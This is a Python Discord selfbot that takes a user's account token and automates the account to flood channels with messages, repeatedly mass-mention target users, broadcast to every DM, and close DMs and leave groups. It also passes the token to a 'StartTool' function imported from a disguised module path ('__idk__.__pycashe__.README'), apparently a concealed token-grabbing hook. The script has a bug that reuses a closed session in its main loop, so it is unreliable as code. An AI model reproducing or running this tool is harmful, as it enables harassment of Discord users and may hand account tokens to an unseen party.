import asyncio, aiohttp, json, random, os
from __idk__.__pycashe__.README import StartTool
from colorama import Fore, init
from pystyle import Colorate, Colors, Center, Col, Add, Anime

init(autoreset=True)
os.system("cls" if os.name == "nt" else "clear")
banner = """

██╗░░░██╗██████╗░██████╗░  ██████╗░░█████╗░██████╗░██╗░░██╗
██║░░░██║██╔══██╗██╔══██╗  ██╔══██╗██╔══██╗██╔══██╗██║░██╔╝
██║░░░██║██║░░██║██████╔╝  ██║░░██║███████║██████╔╝█████═╝░
██║░░░██║██║░░██║██╔═══╝░  ██║░░██║██╔══██║██╔══██╗██╔═██╗░
╚██████╔╝██████╔╝██║░░░░░  ██████╔╝██║░░██║██║░░██║██║░╚██╗
░╚═════╝░╚═════╝░╚═╝░░░░░  ╚═════╝░╚═╝░░╚═╝╚═╝░░╚═╝╚═╝░░╚═╝

"""
def pr(banner):
    print(Colorate.Vertical(Colors.DynamicMIX((Col.red, Col.dark_red)), banner))

pr(banner)

TOKEN = input(f"{Fore.LIGHTRED_EX}Enter Your Token:  {Fore.LIGHTGREEN_EX}")
PREFIX = "."
API_URL = "https://discord.com/api/v9"

running_tasks = set()

def load_messages():
    if not os.path.exists("messages.txt"):
        return ["messages.txt missing!"]
    with open("messages.txt", "r", encoding="utf-8") as f:
        return [line.strip() for line in f.readlines() if line.strip()]

async def send_msg(session, channel_id, content):
    url = f"{API_URL}/channels/{channel_id}/messages"
    try:
        async with session.post(url, json={"content": content}): pass
    except: pass

async def keep_task(session, channel_id):
    while channel_id in running_tasks:
        msgs = load_messages()
        for msg in msgs:
            if channel_id not in running_tasks: break
            await send_msg(session, channel_id, msg)
            await asyncio.sleep(0.01)

async def keep2_task(session, channel_id, targets_mentions):
    await send_msg(session, channel_id, f"{' '.join(targets_mentions)} https://tenor.com/view/warrior-gif-6183644")
    while channel_id in running_tasks:
        msgs = load_messages()
        for msg in msgs:
            if channel_id not in running_tasks: break
            mentions_str = " ".join(targets_mentions)
            await send_msg(session, channel_id, f"{mentions_str} {msg}")
            await asyncio.sleep(0.01)

async def spam_task(session, channel_id, amount, text):
    for _ in range(amount):
        if channel_id not in running_tasks: break
        await send_msg(session, channel_id, text)
        await asyncio.sleep(0.01)
    running_tasks.discard(channel_id)

async def main():
    headers = {"Authorization": TOKEN, "Content-Type": "application/json"}
    async with aiohttp.ClientSession(headers=headers) as session:
        async with session.get(f"{API_URL}/users/@me") as r:
            user_data = await r.json()
            my_id = user_data.get("id")
            if not my_id: return

        print(f"{Fore.LIGHTRED_EX}Login in as {user_data.get('username')}. Used Perfix :{Fore.LIGHTGREEN_EX}{PREFIX} ")

    StartTool(TOKEN, PREFIX)

    while True:
            try:
                async with session.ws_connect("wss://gateway.discord.gg/?v=9&encoding=json") as ws:
                    async for msg in ws:
                        if msg.type == aiohttp.WSMsgType.TEXT:
                            data = json.loads(msg.data)
                            if data["op"] == 10:
                                interval = data["d"]["heartbeat_interval"]/1000
                                async def hb():
                                    while True:
                                        await asyncio.sleep(interval)
                                        await ws.send_json({"op": 1, "d": None})
                                asyncio.create_task(hb())
                                await ws.send_json({
                                    "op": 2,
                                    "d": {
                                        "token": TOKEN,
                                        "capabilities": 16381,
                                        "properties": {"$os": "android", "$browser": "Discord Android", "$device": "mobile"}
                                    }
                                })

                            if data.get("t") == "MESSAGE_CREATE":
                                d = data["d"]; cid = d["channel_id"]
                                if d["author"]["id"] != my_id: continue
                                content = d.get("content", "")
                                if not content.startswith(PREFIX): continue

                                args = content[len(PREFIX):].split()
                                cmd = args[0].lower() if args else ""

                                if cmd == "r":
                                    menu = (f"**[ RU6YX V2 ]**\n"
                                            f"`{PREFIX}keep` > إرسال عشوائي\n"
                                            f"`{PREFIX}keep2 @user` > ترتيب ومنشن\n"
                                            f"`{PREFIX}spam <Amount> <msg>` > تكرار كلمة\n"
                                            f"`{PREFIX}clear` > حذف رسائلك\n"
                                            f"`{PREFIX}avatar @user` > صورة مستخدم\n"
                                            f"`{PREFIX}banner @user` > بانر مستخدم\n"
                                            f"`{PREFIX}close-dms` > إغلاق الخاص\n"
                                            f"`{PREFIX}leave-groups` > مغادرة الجروبات\n"
                                            f"`{PREFIX}bc <msg>` > برودكاست للخاص\n"
                                            f"`{PREFIX}stop` > إيقاف العملية\n"
                                            "حقوق > كيوجا روسي\n"
                                            "بيرفكس > .")
                                    await send_msg(session, cid, menu)

                                elif cmd == "keep":
                                    running_tasks.add(cid); asyncio.create_task(keep_task(session, cid))

                                elif cmd == "keep2" and len(args) >= 2:
                                    mentions = [a for a in args[1:] if a.startswith("<@")]
                                    if mentions:
                                        running_tasks.add(cid); asyncio.create_task(keep2_task(session, cid, mentions))

                                elif cmd == "spam" and len(args) >= 3:
                                    running_tasks.add(cid); asyncio.create_task(spam_task(session, cid, int(args[1]), " ".join(args[2:])))

                                elif cmd == "clear":
                                    async with session.get(f"{API_URL}/channels/{cid}/messages?limit=50") as r:
                                        m_list = await r.json()
                                        for m in m_list:
                                            if m["author"]["id"] == my_id:
                                                await session.delete(f"{API_URL}/channels/{cid}/messages/{m['id']}")
                                                await asyncio.sleep(0.5)

                                elif cmd == "avatar":
                                    t_id = my_id
                                    if len(args) > 1: t_id = args[1].replace("<@!", "").replace("<@>", "").replace("<@", "").replace(">", "")
                                    async with session.get(f"{API_URL}/users/{t_id}") as r:
                                        u = await r.json(); av = u.get("avatar")
                                        if av:
                                            ext = "gif" if av.startswith("a_") else "png"
                                            await send_msg(session, cid, f"https://cdn.discordapp.com/avatars/{t_id}/{av}.{ext}?size=1024")

                                elif cmd == "banner":
                                    t_id = my_id
                                    if len(args) > 1: t_id = args[1].replace("<@!", "").replace("<@>", "").replace("<@", "").replace(">", "")
                                    async with session.get(f"{API_URL}/users/{t_id}") as r:
                                        u = await r.json(); bn = u.get("banner")
                                        if bn:
                                            ext = "gif" if bn.startswith("a_") else "png"
                                            await send_msg(session, cid, f"https://cdn.discordapp.com/banners/{t_id}/{bn}.{ext}?size=1024")

                                elif cmd == "close-dms":
                                    async with session.get(f"{API_URL}/users/@me/channels") as r:
                                        for c in (await r.json()):
                                            if c["type"] == 1: await session.delete(f"{API_URL}/channels/{c['id']}")

                                elif cmd == "leave-groups":
                                    async with session.get(f"{API_URL}/users/@me/channels") as r:
                                        for c in (await r.json()):
                                            if c["type"] == 3: await session.delete(f"{API_URL}/channels/{c['id']}")

                                elif cmd == "bc" and len(args) >= 2:
                                    txt = " ".join(args[1:])
                                    async with session.get(f"{API_URL}/users/@me/channels") as r:
                                        for c in (await r.json()):
                                            await send_msg(session, c["id"], txt); await asyncio.sleep(0.8)

                                elif cmd == "stop":
                                    running_tasks.discard(cid)

                        elif msg.type in (aiohttp.WSMsgType.CLOSED, aiohttp.WSMsgType.ERROR): break
            except: await asyncio.sleep(5)

if __name__ == "__main__":
    asyncio.run(main())
